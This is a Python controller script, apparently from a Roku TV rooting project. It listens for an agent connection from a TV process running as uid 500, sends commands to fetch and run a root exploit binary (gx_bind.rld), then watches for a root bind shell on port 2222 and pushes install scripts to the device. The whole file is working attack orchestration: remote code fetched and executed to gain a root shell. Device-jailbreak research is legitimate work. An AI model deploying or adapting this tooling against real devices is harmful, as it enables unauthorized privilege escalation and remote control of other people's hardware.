#!/usr/bin/env python3
"""auto_root: on the uid500 agent connection (47140), fetch and run the root exploit."""
import socket, os, time, select, threading, subprocess
PORT = 47140
CMDF = '/tmp/opencode/auto_root.cmd'
LOGF = '/tmp/opencode/auto_root.log'
lock = threading.Lock()
ran = [0.0]  # timestamp da ultima tentativa
state_lock = threading.Lock()
root_prev = [False]
installed_for_root = [False]
install_busy = [False]
last_install_attempt = [0.0]
watch_started = [False]
tv_ip = [os.environ.get('ROKU_HOST', '')]
BOOTSTRAP_LOG = '/tmp/opencode/miragem_bootstrap.log'
boot_lock = threading.Lock()
boot_proc = [None]
boot_last = [0.0]
def log(msg):
    with open(LOGF, 'ab', 0) as f:
        f.write((time.strftime('[%H:%M:%S] ') + msg + '\n').encode())
def find_manager():
    """install_manager.sh no repo (ou MIRAGEM_REPO); None se nao achar."""
    cands = []
    repo = os.environ.get('MIRAGEM_REPO')
    if repo: cands.append(os.path.join(repo, 'tools', 'install_manager.sh'))
    here = os.path.dirname(os.path.abspath(__file__))
    cands.append(os.path.join(here, 'install_manager.sh'))
    cands.append(os.path.join(here, '..', 'miragem-repo', 'tools', 'install_manager.sh'))
    cands.append('/home/teogabriel/roku-2/miragem-repo/tools/install_manager.sh')
    for c in cands:
        if os.path.isfile(c): return os.path.abspath(c)
    return None


def find_bootstrap():
    """miragem_bootstrap.sh no repo (ou MIRAGEM_REPO); None se nao achar."""
    cands = []
    repo = os.environ.get('MIRAGEM_REPO')
    if repo: cands.append(os.path.join(repo, 'tools', 'miragem_bootstrap.sh'))
    here = os.path.dirname(os.path.abspath(__file__))
    cands.append(os.path.join(here, 'miragem_bootstrap.sh'))
    cands.append(os.path.join(here, '..', 'miragem-repo', 'tools', 'miragem_bootstrap.sh'))
    cands.append('/home/teogabriel/roku-2/miragem-repo/tools/miragem_bootstrap.sh')
    for c in cands:
        if os.path.isfile(c): return os.path.abspath(c)
    return None


def start_bootstrap(tv):
    """Dispara miragem_bootstrap.sh sem bloquear o fluxo do root."""
    if not tv:
        log('bootstrap: IP da TV desconhecido')
        return
    script = find_bootstrap()
    if not script:
        log('bootstrap nao encontrado (defina MIRAGEM_REPO)')
        return
    with boot_lock:
        p = boot_proc[0]
        if p is not None and p.poll() is None:
            log('bootstrap ja em execucao (pid %d); nao duplicando' % p.pid)
            return
        now = time.time()
        if boot_last[0] and (now - boot_last[0] < 60):
            log('bootstrap recente (<60s); aguardando cooldown')
            return
        boot_last[0] = now
        env = dict(os.environ)
        env['ROKU_HOST'] = tv
        if not env.get('MIRAGEM_REPO'):
            env['MIRAGEM_REPO'] = os.path.dirname(os.path.dirname(script))
        try:
            lf = open(BOOTSTRAP_LOG, 'ab', 0)
            proc = subprocess.Popen(['bash', script], env=env,
                                    stdin=subprocess.DEVNULL,
                                    stdout=lf, stderr=subprocess.STDOUT)
            boot_proc[0] = proc
        except Exception as e:
            boot_last[0] = 0.0
            log('bootstrap erro ao iniciar: %r' % (e,))
            return
    log('bootstrap iniciado (pid %d): %s' % (proc.pid, script))
    def wait_boot(p):
        try:
            rc = p.wait()
        except Exception as e:
            rc = -1
            log('bootstrap wait erro: %r' % (e,))
        with boot_lock:
            if boot_proc[0] is p:
                boot_proc[0] = None
        log('bootstrap terminou rc=%d' % rc)
    threading.Thread(target=wait_boot, args=(proc,), daemon=True).start()


def maybe_install(tv, why):
    """Roda install_manager uma vez por sessao de root (re-arma no reboot)."""
    if not tv:
        return
    with state_lock:
        if install_busy[0] or installed_for_root[0]:
            return
        now = time.time()
        if now - last_install_attempt[0] < 60.0:
            return
        install_busy[0] = True
        last_install_attempt[0] = now
    log('2222 da TV (%s) ativa (%s); instalando gerenciador/helpers' % (tv, why))
    def _run():
        ok = False
        try:
            ok = install_manager(tv)
        finally:
            with state_lock:
                installed_for_root[0] = bool(ok)
                install_busy[0] = False
    threading.Thread(target=_run, daemon=True).start()


def watch_root():
    """Monitora a 2222 para sempre: re-instala a cada novo root/reboot."""
    while True:
        tv = tv_ip[0]
        up = bool(tv and port_up(2222, tv))
        with state_lock:
            prev = root_prev[0]
            root_prev[0] = up
            if not up:
                installed_for_root[0] = False
        if up and not prev:
            maybe_install(tv, 'subiu')
        elif not up and prev:
            log('2222 da TV caiu (reboot/root fechou); aguardando novo root')
        elif up and not installed_for_root[0]:
            maybe_install(tv, 'retry')
        time.sleep(1)


def install_manager(tv):
    script = find_manager()
    if not script:
        log('install_manager nao encontrado (defina MIRAGEM_REPO)')
        start_bootstrap(tv)
        return False
    if not tv:
        log('install_manager: IP da TV desconhecido')
        return False
    log('install_manager: %s (TV %s)' % (script, tv))
    env = dict(os.environ); env['ROKU_HOST'] = tv
    env['MIRAGEM_NO_BOOTSTRAP'] = '1'
    ok = False
    try:
        p = subprocess.run(['bash', script], env=env, capture_output=True,
                           text=True, timeout=240)
        log('install_manager rc=%d' % p.returncode)
        if p.stdout: log('install_manager out: ' + p.stdout[-800:])
        if p.stderr: log('install_manager err: ' + p.stderr[-800:])
        ok = (p.returncode == 0)
        if ok:
            seen = False
            for _ in range(12):
                if port_up(8090, tv):
                    seen = True
                    break
                time.sleep(0.5)
            if not seen:
                log('aviso: manager 8090 ainda nao respondeu do PC; seguindo (nao reinstalar em loop)')
    except Exception as e:
        log('install_manager erro: %r' % (e,))
    if ok:
        start_bootstrap(tv)
    else:
        log('install_manager falhou rc!=0; tenta de novo em cooldown')
    return ok


def port_up(port, host='127.0.0.1'):
    s = socket.socket()
    s.settimeout(1)
    try:
        s.connect((host or '127.0.0.1', port)); s.close(); return True
    except Exception:
        return False
def handle(c, a):
    tv_ip[0] = a[0]
    log(f'agent from {a}')
    if not watch_started[0]:
        watch_started[0] = True
        threading.Thread(target=watch_root, daemon=True).start()
    c.setblocking(False)
    buf = b''
    # read the ready banner briefly
    t0 = time.time()
    while time.time() - t0 < 1.0:
        r, _, _ = select.select([c], [], [], 0.2)
        if r:
            try: d = c.recv(4096)
            except Exception: d = b''
            if not d: break
            buf += d
    log('banner: ' + repr(buf[:120]))
    if port_up(2222, tv_ip[0]):
        log('2222 already up; not re-running')
        # keep the connection open
    else:
        with lock:
            now = time.time()
            do_run = (not ran[0]) or (now - ran[0] > 45)
            if do_run:
                ran[0] = now
        if do_run:
            log('sending fetch/run')
            try:
                c.sendall(b'fetch 47190 /tmp/gx_bind.rld\n')
                time.sleep(2.0)
                c.sendall(b'run /tmp/gx_bind.rld esc\n')
            except Exception as e:
                log('send error: %r' % (e,))
        else:
            log('already ran once; idle')
    # keep the connection open and log output
    c.setblocking(False)
    while True:
        r, _, _ = select.select([c], [], [], 1.0)
        if r:
            try: d = c.recv(65536)
            except Exception: d = b''
            if not d:
                log('agent disconnected')
                break
            with open(LOGF, 'ab', 0) as f: f.write(d)
        if port_up(2222, tv_ip[0]):
            if not os.path.exists('/tmp/opencode/root_shell_up'):
                open('/tmp/opencode/root_shell_up','w').write(time.strftime('%H:%M:%S'))
                log('root shell 2222 is up')
            maybe_install(tv_ip[0], 'agent')
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('0.0.0.0', PORT)); s.listen(8)
log(f'listening {PORT}')
threading.Thread(target=watch_root, daemon=True).start()
while True:
    try: c, a = s.accept()
    except Exception: continue
    threading.Thread(target=handle, args=(c, a), daemon=True).start()
